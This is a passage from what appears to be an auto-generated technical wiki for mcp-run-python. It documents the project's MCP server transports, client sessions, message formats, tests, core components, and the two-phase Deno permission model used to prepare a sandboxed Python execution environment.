    NoSession --> SessionCreated: POST /mcp with initialize request
    
    state SessionCreated {
        [*] --> TransportCreated: Create StreamableHTTPServerTransport
        TransportCreated --> ServerConnected: mcpServer.connect(transport)
        ServerConnected --> SessionStored: Store in transports[sessionId]
    }
    
    SessionCreated --> Active: Return session ID in response
    
    Active --> Active: POST /mcp with session ID (tool calls)
    Active --> Active: GET /mcp with session ID (notifications)
    
    Active --> Terminated: DELETE /mcp with session ID
    Active --> Terminated: transport.onclose event
    
    Terminated --> [*]: Remove from transports map
```

The session lifecycle is managed through:
1. **Initialization**: Client sends an `initialize` request without a session ID
2. **Session Creation**: Server generates a UUID and stores the transport
3. **Request Handling**: Subsequent requests include the session ID in headers
4. **Cleanup**: Session is removed when explicitly terminated or transport closes

Sources: [mcp_run_python/deno/src/main.ts:170-250]()

### Request Handling

The HTTP server implements a routing system that dispatches requests based on method and path:

```typescript
const server = http.createServer(async (req, res) => {
  const url = httpGetUrl(req)
  
  function match(method: string, path: string): boolean {
    if (url.pathname === path) {
      pathMatch = true
      return req.method === method
    }
    return false
  }
  
  if (match('POST', '/mcp')) {
    // Handle initialization or tool requests
  } else if (match('GET', '/mcp')) {
    // Handle notifications
  } else if (match('DELETE', '/mcp')) {
    // Handle termination
  }
})
```

Each handler validates the session ID from the `mcp-session-id` header and retrieves the corresponding transport from the `transports` map.

Sources: [mcp_run_python/deno/src/main.ts:175-244]()

### Client Usage

Python clients connect using the `streamablehttp_client` context manager:

```python
url = f'http://localhost:{port}/mcp'

async with streamablehttp_client(url) as (read_stream, write_stream, _):
    async with ClientSession(read_stream, write_stream) as session:
        await session.initialize()
        result = await session.call_tool('run_python_code', {'python_code': code})
```

Sources: [tests/test_mcp_servers.py:46-48]()

## Client-Side Integration

### Python MCP Client

The Python side uses the `mcp` package to act as an MCP client. The integration is primarily in `code_sandbox.py`:

**Client Connection Flow**

```mermaid
sequenceDiagram
    participant App as Application Code
    participant Sandbox as code_sandbox()
    participant PrepEnv as async_prepare_deno_env()
    participant Client as stdio_client()
    participant Session as ClientSession
    participant Deno as Deno MCP Server
    
    App->>Sandbox: Enter context manager
    Sandbox->>PrepEnv: Prepare Deno environment
    PrepEnv-->>Sandbox: DenoEnv (args, cwd)
    
    Sandbox->>Client: stdio_client(StdioServerParameters)
    Client->>Deno: Spawn deno process
    Client-->>Sandbox: (read, write) streams
    
    Sandbox->>Session: ClientSession(read, write)
    Session->>Deno: Initialize connection
    Deno-->>Session: Server capabilities
    
    Session-->>Sandbox: Active session
    Sandbox-->>App: CodeSandbox instance
    
    loop Code Execution
        App->>Sandbox: eval(code)
        Sandbox->>Session: call_tool('run_python_code')
        Session->>Deno: Tool request
        Deno-->>Session: Tool response
        Session-->>Sandbox: Result
        Sandbox-->>App: Parsed result
    end
```

Sources: [mcp_run_python/code_sandbox.py:54-90]()

### Session Configuration

The `ClientSession` can be configured with optional logging callbacks:

```python
async def logging_callback_(params: LoggingMessageNotificationParams) -> None:
    log_handler(params.level, params.data)

async with ClientSession(read, write, logging_callback=logging_callback) as session:
    await session.set_logging_level('debug')
    # ... use session
```

The logging callback receives `LoggingMessageNotificationParams` from the server and can forward them to application-specific log handlers.

Sources: [mcp_run_python/code_sandbox.py:77-89]()

## Message Format and Response Types

### Request Format

Tool calls follow the JSON-RPC 2.0 format with MCP extensions:

```json
{
  "jsonrpc": "2.0",
  "id": 1,
  "method": "tools/call",
  "params": {
    "name": "run_python_code",
    "arguments": {
      "python_code": "print('hello')",
      "global_variables": {}
    }
  }
}
```

### Response Format

Responses include a `content` array with `TextContent` blocks:

```json
{
  "jsonrpc": "2.0",
  "id": 1,
  "result": {
    "content": [
      {
        "type": "text",
        "text": "<status>success</status><output>\nhello\n</output>"
      }
    ]
  }
}
```

The text content can be formatted as XML (default) or JSON based on the `returnMode` parameter.

Sources: [mcp_run_python/deno/src/main.ts:101-118](), [tests/test_mcp_servers.py:188-192]()

## Testing MCP Integration

The test suite validates both transport mechanisms:

**Test Fixture Architecture**

```mermaid
graph TB
    subgraph "Test Fixture"
        Fixture["fixture_run_mcp_session"]
        Param["params=['stdio', 'streamable_http']"]
    end
    
    subgraph "Stdio Test Path"
        StdioSetup["async_prepare_deno_env('stdio')"]
        StdioClient["stdio_client()"]
        StdioSession["ClientSession"]
    end
    
    subgraph "HTTP Test Path"
        HTTPSetup["async_prepare_deno_env('streamable_http')"]
        HTTPSpawn["subprocess.Popen(['deno', ...])"]
        HTTPWait["wait_for_server()"]
        HTTPClient["streamablehttp_client()"]
        HTTPSession["ClientSession"]
    end
    
    subgraph "Test Cases"
        ListTools["test_list_tools()"]
        RunCode["test_run_python_code()"]
        Install["test_install_run_python_code()"]
    end
    
    Fixture --> Param
    Param --> StdioSetup
    Param --> HTTPSetup
    
    StdioSetup --> StdioClient
    StdioClient --> StdioSession
    
    HTTPSetup --> HTTPSpawn
    HTTPSpawn --> HTTPWait
    HTTPWait --> HTTPClient
    HTTPClient --> HTTPSession
    
    StdioSession --> ListTools
    HTTPSession --> ListTools
    
    StdioSession --> RunCode
    HTTPSession --> RunCode
    
    StdioSession --> Install
```

The `run_mcp_session` fixture is parameterized to run each test with both transport mechanisms, ensuring protocol compatibility across transports.

Key test scenarios:
- **Tool listing**: Verify the `run_python_code` tool is exposed with correct schema
- **Code execution**: Test Python code execution with various dependencies
- **Error handling**: Validate error responses for invalid code
- **Logging**: Confirm log messages flow from server to client

Sources: [tests/test_mcp_servers.py:25-229]()

## Error Handling

The MCP integration handles errors at multiple levels:

| Error Type | Handler | Response Format |
|-----------|---------|-----------------|
| Invalid session ID | HTTP router | 400 Bad Request with plain text |
| Missing initialize request | HTTP router | 400 Bad Request with JSON-RPC error |
| Tool execution error | Tool handler | Success response with error details in text content |
| Transport errors | SDK | Automatic connection cleanup |

Note that Python execution errors (e.g., `NameError`, `ImportError`) are not treated as protocol errors. They are returned as successful tool responses with `status: 'run-error'` in the content.

Sources: [mcp_run_python/deno/src/main.ts:189-243]()

---

# Page: Core Components

# Core Components

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [mcp_run_python/_cli.py](mcp_run_python/_cli.py)
- [mcp_run_python/deno/src/main.ts](mcp_run_python/deno/src/main.ts)
- [mcp_run_python/main.py](mcp_run_python/main.py)

</details>



This document provides detailed technical documentation of the major components in the mcp-run-python system. Each component is described with its primary responsibilities, key code entities, and relationships to other components.

For architectural context and how these components fit into the overall system flow, see [Architecture](#5). For implementation details of specific subsystems, see the child pages under this section.

## Component Overview

The system consists of five major components that work together to provide secure Python code execution through the MCP protocol:

```mermaid
graph TB
    subgraph "Python Layer"
        CLI["CLI Component<br/>_cli.py::cli_logic()"]
        EnvPrep["Environment Preparation<br/>main.py::prepare_deno_env()"]
        AsyncEnvPrep["main.py::async_prepare_deno_env()"]
        CodeSandbox["code_sandbox.py::code_sandbox()"]
        
        CLI -->|"calls"| EnvPrep
        CodeSandbox -->|"uses"| AsyncEnvPrep
        AsyncEnvPrep -->|"wraps"| EnvPrep
    end
    
    subgraph "Deno Runtime"
        MainTS["MCP Server<br/>main.ts::main()"]
        CreateServer["main.ts::createServer()"]
        RunStdio["main.ts::runStdio()"]
        RunHTTP["main.ts::runStreamableHttp()"]
        InstallDeps["main.ts::installDeps()"]
        
        MainTS -->|"delegates to"| CreateServer
        MainTS -->|"delegates to"| RunStdio
        MainTS -->|"delegates to"| RunHTTP
        MainTS -->|"delegates to"| InstallDeps
    end
    
    subgraph "Execution Layer"
        RunCodeClass["Execution Engine<br/>runCode.ts::RunCode"]
        PyodideLoader["runCode.ts::loadPyodide()"]
        PrepareEnv["runCode.ts::preparePyEnv()"]
        
        RunCodeClass -->|"uses"| PyodideLoader
        RunCodeClass -->|"uses"| PrepareEnv
    end
    
    EnvPrep -->|"spawns subprocess"| MainTS
    CreateServer -->|"instantiates"| RunCodeClass
    InstallDeps -->|"instantiates"| RunCodeClass
```

**Sources:** [mcp_run_python/main.py:1-214](), [mcp_run_python/_cli.py:1-73](), [mcp_run_python/deno/src/main.ts:1-357]()

## Component Relationships and Data Flow

The following diagram illustrates how data and control flow between components during typical operations:

```mermaid
sequenceDiagram
    participant CLI as "_cli.py::cli_logic()"
    participant Prep as "main.py::prepare_deno_env()"
    participant DenoEnv as "DenoEnv dataclass"
    participant MainTS as "main.ts::main()"
    participant CreateSrv as "main.ts::createServer()"
    participant RunCode as "runCode.ts::RunCode"
    
    CLI->>Prep: "prepare_deno_env(mode, deps, ...)"
    Prep->>Prep: "Create temp directory"
    Prep->>Prep: "Copy deno files to temp"
    Prep->>Prep: "_deno_install_args(deps)"
    Prep->>MainTS: "subprocess.Popen('deno run ... noop')"
    MainTS->>RunCode: "installDeps(deps)"
    RunCode-->>MainTS: "success/error"
    MainTS-->>Prep: "exit code"
    Prep->>Prep: "_deno_run_args(mode, ...)"
    Prep->>DenoEnv: "DenoEnv(cwd, args)"
    Prep-->>CLI: "yield DenoEnv"
    CLI->>MainTS: "subprocess.run(env.args)"
    MainTS->>CreateSrv: "createServer(deps, returnMode)"
    CreateSrv->>RunCode: "new RunCode()"
    CreateSrv-->>MainTS: "McpServer instance"
```

**Sources:** [mcp_run_python/_cli.py:16-61](), [mcp_run_python/main.py:76-137](), [mcp_run_python/deno/src/main.ts:20-59]()

## Python Orchestration Components

### Environment Preparation Module

The `main.py` module provides the core orchestration logic for setting up and managing the Deno runtime environment.

| Function | Purpose | Key Operations |
|----------|---------|----------------|
| `prepare_deno_env()` | Synchronous environment setup | Creates temp directory, copies Deno files, installs dependencies, yields `DenoEnv` |
| `async_prepare_deno_env()` | Async variant of environment setup | Wraps `prepare_deno_env()` using `_asyncify()` |
| `run_mcp_server()` | Complete server lifecycle management | Calls `prepare_deno_env()`, spawns subprocess, handles cleanup |

**Key Data Structures:**

```python
@dataclass
class DenoEnv:
    cwd: Path          # Working directory for Deno subprocess
    args: list[str]    # Command-line arguments for 'deno run'
```

The `DenoEnv` dataclass encapsulates all information needed to spawn the Deno subprocess in the correct environment.

**Two-Phase Initialization:**

The environment preparation follows a two-phase pattern:

1. **Dependency Installation Phase** ([main.py:111-124]())
   - Spawns subprocess with `_deno_install_args()` which includes `--allow-write=./node_modules`
   - Runs `main.ts noop` mode to trigger dependency installation
   - Captures and forwards log output via `deps_log_handler`

2. **Execution Environment Phase** ([main.py:126-133]())
   - Builds args with `_deno_run_args()` which uses `--allow-read=./node_modules` (no write permission)
   - Returns `DenoEnv` with read-only access to installed dependencies

**Sources:** [mcp_run_python/main.py:70-214]()

### CLI Component

The `_cli.py` module provides the command-line interface and argument parsing.

**Core Function:** `cli_logic(args_list)` ([_cli.py:16-61]())

**Supported Modes:**
- `stdio`: Process-based communication using stdin/stdout
- `streamable-http`: HTTP transport with stateful sessions
- `streamable-http-stateless`: HTTP transport without session management
- `example`: Runs a demonstration script

**Key Arguments:**

| Argument | Type | Purpose |
|----------|------|---------|
| `--port` | int | HTTP server port (default: 3001) |
| `--deps` | str | Comma-separated list of Python packages to install |
| `--disable-networking` | flag | Blocks network access during code execution |
| `--verbose` | flag | Enables debug logging |
| `--version` | flag | Displays version and exits |

The CLI delegates to `run_mcp_server()` after parsing arguments and provides a `deps_log_handler` callback to format installation logs.

**Sources:** [mcp_run_python/_cli.py:1-73]()

## Deno Runtime Components

### MCP Server Entry Point

The `main.ts` file serves as the entry point for the Deno runtime and orchestrates all server modes.

**Main Function Flow:**

```mermaid
graph TB
    MainFunc["main.ts::main()"]
    ParseArgs["parseArgs(Deno.args)"]
    
    MainFunc -->|"parse flags"| ParseArgs
    
    ParseArgs -->|"args[0] === 'stdio'"| RunStdio["runStdio(deps, returnMode)"]
    ParseArgs -->|"args[0] === 'streamable_http'"| RunHTTP["runStreamableHttp(port, deps, returnMode, false)"]
    ParseArgs -->|"args[0] === 'streamable_http_stateless'"| RunHTTPStateless["runStreamableHttp(port, deps, returnMode, true)"]
    ParseArgs -->|"args[0] === 'example'"| Example["example(deps)"]
    ParseArgs -->|"args[0] === 'noop'"| InstallDeps["installDeps(deps)"]
    
    RunStdio -->|"creates"| McpServer1["McpServer + StdioServerTransport"]
    RunHTTP -->|"creates"| McpServer2["McpServer + StreamableHTTPServerTransport"]
    RunHTTPStateless -->|"creates"| McpServer3["McpServer + StreamableHTTPServerTransport"]
```

**Sources:** [mcp_run_python/deno/src/main.ts:20-59]()

### Server Factory Function

The `createServer(deps, returnMode)` function ([main.ts:64-125]()) creates and configures an `McpServer` instance with the `run_python_code` tool.

**Server Configuration:**

```typescript
new McpServer(
  {
    name: 'MCP Run Python',
    version: VERSION,
  },
  {
    instructions: 'Call the "run_python_code" tool with the Python code to run.',
    capabilities: { logging: {} },
  }
)
```

**Tool Registration:** ([main.ts:93-123]())

| Parameter | Schema | Description |
|-----------|--------|-------------|
| `python_code` | `z.string()` | Python code to execute |
| `global_variables` | `z.record(z.string(), z.any()).default({})` | Global variables available during execution |

The tool handler:
1. Instantiates a `RunCode` instance
2. Calls `runCode.run(deps, logCallback, codeFile, global_variables, useJson)`
3. Formats results using `asXml()` or `asJson()`
4. Returns `ToolResult` with `TextContent`

**Sources:** [mcp_run_python/deno/src/main.ts:64-125]()

### Transport Implementations

The server supports three transport modes, each implemented as a separate function:

#### Stdio Transport

**Function:** `runStdio(deps, returnMode)` ([main.ts:296-300]())

Creates a single `McpServer` instance connected to `StdioServerTransport`. Used for local process communication and subprocess integration.

#### HTTP Stateful Transport

**Function:** `createStatefulHttpServer(deps, returnMode)` ([main.ts:214-291]())

Implements session management with the following endpoints:
- `POST /mcp`: Initialize session (with `mcp-session-id` header) or send requests
- `GET /mcp`: Server-to-client notifications (requires session ID)
- `DELETE /mcp`: Session termination

Session lifecycle:
1. Client sends `POST /mcp` with initialize request (no session ID)
2. Server generates UUID via `randomUUID()` and returns in response
3. Server stores `StreamableHTTPServerTransport` in `transports[sessionId]` map
4. Subsequent requests reuse the same transport
5. Transport cleanup occurs on `onclose` event

**Sources:** [mcp_run_python/deno/src/main.ts:214-291]()

#### HTTP Stateless Transport

**Function:** `createStatelessHttpServer(deps, returnMode)` ([main.ts:181-212]())

Creates a fresh `McpServer` and `StreamableHTTPServerTransport` for each request. No session state is maintained. The transport and server are closed when the response completes.

**Sources:** [mcp_run_python/deno/src/main.ts:181-212]()

## Execution Engine Component

The `RunCode` class in `runCode.ts` manages Pyodide initialization, dependency installation, and Python code execution. This is covered in detail in [Code Execution Engine](#6.3).

Key responsibilities:
- Loading Pyodide runtime
- Installing packages via micropip
- Executing Python code with output capture
- Serializing return values to JSON/XML

## Dependency Installation Component

The `installDeps(deps)` function ([main.ts:305-315]()) provides standalone dependency installation:

```mermaid
graph LR
    InstallDeps["main.ts::installDeps(deps)"]
    RunCode["new RunCode()"]
    RunMethod["runCode.run(deps, logCallback)"]
    
    InstallDeps -->|"instantiate"| RunCode
    RunCode -->|"call"| RunMethod
    RunMethod -->|"status !== 'success'"| ExitError["Deno.exit(1)"]
    RunMethod -->|"status === 'success'"| Return["return"]
```

This function is invoked by the `noop` mode ([main.ts:42-44]()) during the dependency installation phase managed by `prepare_deno_env()`.

**Sources:** [mcp_run_python/deno/src/main.ts:305-315](), [mcp_run_python/main.py:111-124]()

## Component Integration Summary

The following table summarizes the primary interfaces between components:

| From Component | To Component | Interface | Purpose |
|----------------|--------------|-----------|---------|
| CLI | `prepare_deno_env()` | Function call | Environment setup |
| `prepare_deno_env()` | Deno subprocess | `subprocess.Popen()` | Dependency installation |
| `prepare_deno_env()` | Deno subprocess | `subprocess.run()` | Server execution (via returned `DenoEnv`) |
| `main.ts::main()` | `createServer()` | Function call | Server instantiation |
| `createServer()` | `RunCode` | Class instantiation | Execution engine creation |
| `McpServer` | Tool handler | Callback | Code execution requests |
| Tool handler | `RunCode.run()` | Method call | Python code execution |
| `main.ts` | `StdioServerTransport` / `StreamableHTTPServerTransport` | MCP SDK classes | Protocol transport |

**Sources:** [mcp_run_python/main.py:1-214](), [mcp_run_python/_cli.py:1-73](), [mcp_run_python/deno/src/main.ts:1-357]()

---

# Page: Environment Preparation

# Environment Preparation

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [build/prepare_env.py](build/prepare_env.py)
- [mcp_run_python/main.py](mcp_run_python/main.py)

</details>



## Purpose and Scope

Environment preparation is the initialization phase where `mcp-run-python` creates an isolated Deno runtime environment, copies necessary TypeScript files, and installs Python dependencies before code execution begins. This module implements the two-phase security model that separates dependency installation (with write permissions) from code execution (read-only permissions).

For information about the actual dependency installation logic that runs inside Pyodide, see [Dependency Management](#6.2). For details on how the prepared environment is used to spawn MCP servers, see [MCP Server Implementation](#6.4). For the Python orchestration layer that coordinates this process, see [Python Orchestration Layer](#5.2).

## Core Functions Overview

The environment preparation system provides two primary functions exported from `mcp_run_python/main.py`:

| Function | Type | Purpose |
|----------|------|---------|
| `prepare_deno_env` | Synchronous context manager | Creates temporary Deno environment with installed dependencies |
| `async_prepare_deno_env` | Async context manager | Async wrapper around `prepare_deno_env` using thread pool |
| `run_mcp_server` | Synchronous function | Convenience function that prepares environment and runs server |

All three functions share the same parameter signature for consistency.

**Sources:** [mcp_run_python/main.py:14](), [mcp_run_python/main.py:76-103](), [mcp_run_python/main.py:139-163]()

## Environment Preparation Lifecycle

```mermaid
sequenceDiagram
    participant Caller as "Caller<br/>(code_sandbox/CLI)"
    participant PrepEnv as "prepare_deno_env<br/>(Context Manager)"
    participant TempDir as "Temporary<br/>Directory"
    participant DenoInstall as "Deno Process<br/>(Install Phase)"
    participant Pyodide as "Pyodide Runtime<br/>(in Deno)"
    
    Caller->>PrepEnv: "__enter__(mode, dependencies, ...)"
    
    rect rgb(245, 245, 245)
        Note over PrepEnv,TempDir: Temporary Directory Setup
        PrepEnv->>TempDir: "tempfile.mkdtemp()"
        TempDir-->>PrepEnv: "/tmp/xyz/mcp-run-python"
        PrepEnv->>PrepEnv: "shutil.copytree(src/deno, cwd)"
        Note over PrepEnv: "Copies: src/main.ts,<br/>src/runCode.ts,<br/>deno.jsonc, etc."
    end
    
    rect rgb(245, 245, 245)
        Note over PrepEnv,Pyodide: Phase 1: Dependency Installation
        PrepEnv->>PrepEnv: "_deno_install_args(deps)"
        Note over PrepEnv: "Args: [run, --allow-net,<br/>--allow-write=./node_modules,<br/>src/main.ts, noop, --deps=...]"
        PrepEnv->>DenoInstall: "subprocess.Popen(args, cwd)"
        DenoInstall->>Pyodide: "Load Pyodide + micropip"
        DenoInstall->>Pyodide: "Run prepare_env(deps)"
        Pyodide->>Pyodide: "micropip.install(packages)"
        Pyodide-->>DenoInstall: "Success/Error"
        DenoInstall-->>PrepEnv: "returncode=0"
        
        alt "Non-zero exit code"
            DenoInstall-->>PrepEnv: "returncode != 0"
            PrepEnv->>PrepEnv: "raise RuntimeError"
        end
    end
    
    rect rgb(245, 245, 245)
        Note over PrepEnv,Caller: Yield Environment
        PrepEnv->>PrepEnv: "_deno_run_args(mode, ...)"
        Note over PrepEnv: "Args: [run, --allow-net,<br/>--allow-read=./node_modules,<br/>src/main.ts, {mode}, ...]"
        PrepEnv->>PrepEnv: "DenoEnv(cwd, args)"
        PrepEnv-->>Caller: "yield DenoEnv"
    end
    
    Note over Caller: "Caller uses DenoEnv to spawn<br/>Deno server process"
    
    Caller->>PrepEnv: "__exit__()"
    PrepEnv->>TempDir: "shutil.rmtree(cwd)"
    TempDir-->>PrepEnv: "Cleanup complete"
```

**Diagram: Environment Preparation Lifecycle**

This sequence shows how `prepare_deno_env` orchestrates the complete lifecycle from temporary directory creation through dependency installation to environment teardown.

**Sources:** [mcp_run_python/main.py:104-136]()

## The DenoEnv Dataclass

The `DenoEnv` dataclass encapsulates the prepared environment configuration returned by the preparation functions:

```python
@dataclass
class DenoEnv:
    cwd: Path        # Working directory containing Deno files
    args: list[str]  # Command-line arguments for deno run
```

This simple structure contains everything needed to spawn a Deno subprocess:
- `cwd`: The temporary directory where Deno files were copied (e.g., `/tmp/xyz/mcp-run-python`)
- `args`: The complete argument list for the Deno command (e.g., `['run', '--allow-net', '--allow-read=./node_modules', ...]`)

Callers use these values to invoke Deno: `subprocess.run(('deno', *env.args), cwd=env.cwd)`.

**Sources:** [mcp_run_python/main.py:70-73]()

## Two-Phase Initialization Model

Environment preparation implements a security-critical two-phase model using separate Deno process invocations with different permission sets:

```mermaid
graph TB
    subgraph Phase1["Phase 1: Dependency Installation"]
        P1Start["Start Phase 1"]
        P1Args["_deno_install_args()"]
        P1Perms["Permissions:<br/>--allow-net<br/>--allow-read=./node_modules<br/>--allow-write=./node_modules"]
        P1Mode["Mode: noop"]
        P1Exec["Execute: deno run"]
        P1Install["Install via micropip"]
        P1Write["Write to node_modules/"]
        
        P1Start --> P1Args
        P1Args --> P1Perms
        P1Perms --> P1Mode
        P1Mode --> P1Exec
        P1Exec --> P1Install
        P1Install --> P1Write
    end
    
    subgraph Phase2["Phase 2: Code Execution"]
        P2Start["Start Phase 2"]
        P2Args["_deno_run_args()"]
        P2Perms["Permissions:<br/>--allow-net (conditional)<br/>--allow-read=./node_modules"]
        P2Mode["Mode: stdio/<br/>streamable_http/<br/>streamable_http_stateless"]
        P2Exec["Execute: deno run"]
        P2Server["Start MCP Server"]
        P2ReadOnly["Read from node_modules/"]
        
        P2Start --> P2Args
        P2Args --> P2Perms
        P2Perms --> P2Mode
        P2Mode --> P2Exec
        P2Exec --> P2Server
        P2Server --> P2ReadOnly
    end
    
    P1Write -.Phase 1 Complete.-> P2Start
    
    style Phase1 fill:#f9f9f9
    style Phase2 fill:#f9f9f9
```

**Diagram: Two-Phase Permission Model**

### Phase 1: Dependency Installation

The first phase runs with **write permissions** to `./node_modules`:

| Aspect | Configuration |
|--------|---------------|
| Entry Point | `_deno_install_args()` at [mcp_run_python/main.py:165-177]() |
| Permissions | `--allow-net`, `--allow-read=./node_modules`, `--allow-write=./node_modules` |
| Mode | `noop` - runs environment setup then exits |
| Purpose | Install Python packages via micropip into `node_modules/` |
| Process Lifecycle | Short-lived; exits after installation completes |

The `noop` mode triggers dependency installation via the embedded `prepare_env.py` code but doesn't start the MCP server.

### Phase 2: Code Execution

The second phase runs with **read-only permissions**:

| Aspect | Configuration |
|--------|---------------|
| Entry Point | `_deno_run_args()` at [mcp_run_python/main.py:180-205]() |
| Permissions | `--allow-net` (conditional), `--allow-read=./node_modules` |
| Mode | `stdio`, `streamable_http`, `streamable_http_stateless`, or `example` |
| Purpose | Execute user code with access to installed dependencies |
| Process Lifecycle | Long-lived; runs until explicitly terminated |

**Security Rationale:** By removing write permissions in Phase 2, malicious user code cannot tamper with installed dependencies or inject backdoors into the package cache. This isolation is critical for multi-tenant scenarios.

**Sources:** [mcp_run_python/main.py:165-205]()

## Temporary Directory Management

### Directory Creation and Structure

The preparation process creates a temporary directory hierarchy:

```
/tmp/<random>/mcp-run-python/     # Root temporary directory
├── src/
│   ├── main.ts                    # MCP server entry point
│   ├── runCode.ts                 # Pyodide execution engine
│   └── prepareEnvCode.ts          # Embedded prepare_env.py
├── deno.jsonc                     # Deno configuration
├── deno.lock                      # Dependency lock file
└── node_modules/                  # Created during Phase 1
    └── <installed packages>
```

### Directory Lifecycle Operations

| Operation | Location | Behavior |
|-----------|----------|----------|
| Creation | [mcp_run_python/main.py:104]() | `Path(tempfile.mkdtemp()) / 'mcp-run-python'` |
| Population | [mcp_run_python/main.py:106-108]() | `shutil.copytree(src, cwd, ignore=shutil.ignore_patterns('node_modules'))` |
| Cleanup | [mcp_run_python/main.py:136]() | `shutil.rmtree(cwd)` in `finally` block |

**Note:** The source directory `src` points to `Path(__file__).parent / 'deno'`, which is the bundled Deno TypeScript code within the installed Python package.

**Cleanup Guarantee:** The `finally` block ensures temporary directory removal even if dependency installation fails or the process is interrupted. This prevents disk space leaks.

**Sources:** [mcp_run_python/main.py:104-136]()

## Deno Argument Construction

Two helper functions construct the Deno command-line arguments for each phase:

### Installation Phase Arguments (_deno_install_args)

```python
def _deno_install_args(dependencies: list[str] | None = None) -> list[str]:
    args = [
        'run',
        '--allow-net',                    # Network access for downloading packages
        '--allow-read=./node_modules',    # Read access to node_modules
        '--allow-write=./node_modules',   # Write access for installation
        '--node-modules-dir=auto',        # Enable Node.js compatibility
        'src/main.ts',                    # Entry point
        'noop',                           # Mode that installs deps then exits
    ]
    if dependencies is not None:
        args.append(f'--deps={",".join(dependencies)}')
    return args
```

**Key Parameters:**
- `--node-modules-dir=auto`: Required for Deno to use npm packages (Pyodide comes from npm)
- `--deps=<packages>`: Comma-separated list of Python packages to install

### Execution Phase Arguments (_deno_run_args)

```python
def _deno_run_args(
    mode: Mode,
    *,
    http_port: int | None = None,
    dependencies: list[str] | None = None,
    return_mode: Literal['json', 'xml'] = 'xml',
    allow_networking: bool = True,
) -> list[str]:
    args = ['run']
    if allow_networking:
        args += ['--allow-net']              # Conditional network access
    args += [
        '--allow-read=./node_modules',       # Read-only access to dependencies
        '--node-modules-dir=auto',           # Node.js compatibility
        'src/main.ts',                       # Entry point
        mode,                                # stdio/streamable_http/etc.
        f'--return-mode={return_mode}',      # xml or json output format
    ]
    if dependencies is not None:
        args.append(f'--deps={",".join(dependencies)}')
    if http_port is not None:
        if mode in ('streamable_http', 'streamable_http_stateless'):
            args.append(f'--port={http_port}')
        else:
            raise ValueError('Port is only supported for `streamable_http` modes')
    return args
```

**Notable Differences from Phase 1:**
- **No `--allow-write`**: Read-only access prevents tampering
- **Conditional `--allow-net`**: Controlled by `allow_networking` parameter
- **Mode parameter**: Actual execution mode instead of `noop`
- **Additional flags**: `--return-mode`, `--port` for execution configuration

**Sources:** [mcp_run_python/main.py:165-205]()

## Async Variant Implementation

The `async_prepare_deno_env` function provides an async context manager interface by wrapping the synchronous version:

```mermaid
graph LR
    AsyncCall["async_prepare_deno_env()"]
    Asyncify1["_asyncify(prepare_deno_env, ...)"]
    ThreadPool["Thread Pool Executor"]
    SyncCM["Synchronous Context Manager"]
    Enter["_asyncify(ct.__enter__)"]
    Yield["yield DenoEnv"]
    Exit["_asyncify(ct.__exit__, ...)"]
    
    AsyncCall --> Asyncify1
    Asyncify1 --> ThreadPool
    ThreadPool --> SyncCM
    SyncCM --> Enter
    Enter --> Yield
    Yield --> Exit
    
    style ThreadPool fill:#f9f9f9
```

**Diagram: Async Wrapper Architecture**

The implementation uses `asyncio.get_event_loop().run_in_executor()` with Python's default thread pool to run blocking operations:

```python
async def _asyncify(func: Callable[P, T], *args: P.args, **kwargs: P.kwargs) -> T:
    return await asyncio.get_event_loop().run_in_executor(
        None, partial(func, *args, **kwargs)
    )
```

**Why This Approach:** 
- Maintains compatibility with async frameworks (FastAPI, asyncio-based code)
- Avoids blocking the event loop during directory operations and subprocess spawning
- Simple delegation pattern with minimal overhead

**Lifecycle:**
1. `_asyncify(prepare_deno_env, ...)` creates the synchronous context manager in a thread
2. `_asyncify(ct.__enter__)` enters the context in a thread, performing all setup
3. `yield` returns the `DenoEnv` to the caller
4. `_asyncify(ct.__exit__, ...)` exits the context in a thread, performing cleanup

**Sources:** [mcp_run_python/main.py:139-163](), [mcp_run_python/main.py:208-213]()

## Parameter Reference

Both `prepare_deno_env` and `async_prepare_deno_env` accept identical parameters:

| Parameter | Type | Default | Description |
|-----------|------|---------|-------------|
| `mode` | `Mode` | (required) | Execution mode: `'stdio'`, `'streamable_http'`, `'streamable_http_stateless'`, `'example'` |
| `http_port` | `int \| None` | `None` | Port for HTTP modes; required if mode is `streamable_http*` |
| `dependencies` | `list[str] \| None` | `None` | Python packages to install (e.g., `['numpy', 'pandas']`) |
| `return_mode` | `Literal['json', 'xml']` | `'xml'` | Output format for tool results |
| `deps_log_handler` | `LogHandler \| None` | `None` | Callback for dependency installation logs |
| `allow_networking` | `bool` | `True` | Whether to grant network access to user code |

### The LogHandler Type

```python
LoggingLevel = Literal['debug', 'info', 'notice', 'warning', 'error', 
                       'critical', 'alert', 'emergency']
LogHandler = Callable[[LoggingLevel, str], None]
```

When provided, `deps_log_handler` receives structured log messages during dependency installation. The handler function is called with parsed log level and message for each line of output from the installation phase.

**Log Parsing Logic:** Output lines are split on `'|'` to extract level and message. If no separator exists, the level defaults to `'info'`.

**Sources:** [mcp_run_python/main.py:17-19](), [mcp_run_python/main.py:114-121]()

## Integration with Other Components

```mermaid
graph TB
    subgraph Callers["Entry Points"]
        CLI["_cli.py:cli_logic()"]
        CodeSandbox["code_sandbox.py:code_sandbox()"]
        RunServer["main.py:run_mcp_server()"]
    end
    
    subgraph PrepLayer["Environment Preparation"]
        PrepSync["prepare_deno_env()"]
        PrepAsync["async_prepare_deno_env()"]
        DenoEnv["DenoEnv(cwd, args)"]
    end
    
    subgraph Runtime["Deno Runtime"]
        DenoProc["Deno Subprocess"]
        MainTS["deno/src/main.ts"]
        McpServer["MCP Server"]
    end
    
    CLI -->|"uses"| PrepSync
    CodeSandbox -->|"uses"| PrepAsync
    RunServer -->|"uses"| PrepSync
    
    PrepSync -->|"yields"| DenoEnv
    PrepAsync -->|"yields"| DenoEnv
    
    DenoEnv -->|"spawned with"| DenoProc
    DenoProc -->|"executes"| MainTS
    MainTS -->|"starts"| McpServer
    
    style PrepLayer fill:#f9f9f9
```

**Diagram: Environment Preparation in System Context**

### CLI Integration

The CLI (`_cli.py`) uses the synchronous `prepare_deno_env` directly:

```python
with prepare_deno_env(mode, dependencies=deps, ...) as env:
    subprocess.run(('deno', *env.args), cwd=env.cwd)
```

**Sources:** [mcp_run_python/_cli.py]() (referenced in usage), [mcp_run_python/main.py:48-67]()

### Code Sandbox Integration

The `code_sandbox` async API uses `async_prepare_deno_env` to avoid blocking the event loop:

```python
async with async_prepare_deno_env('stdio', dependencies=deps) as env:
    process = await asyncio.create_subprocess_exec(
        'deno', *env.args, cwd=env.cwd, ...
    )
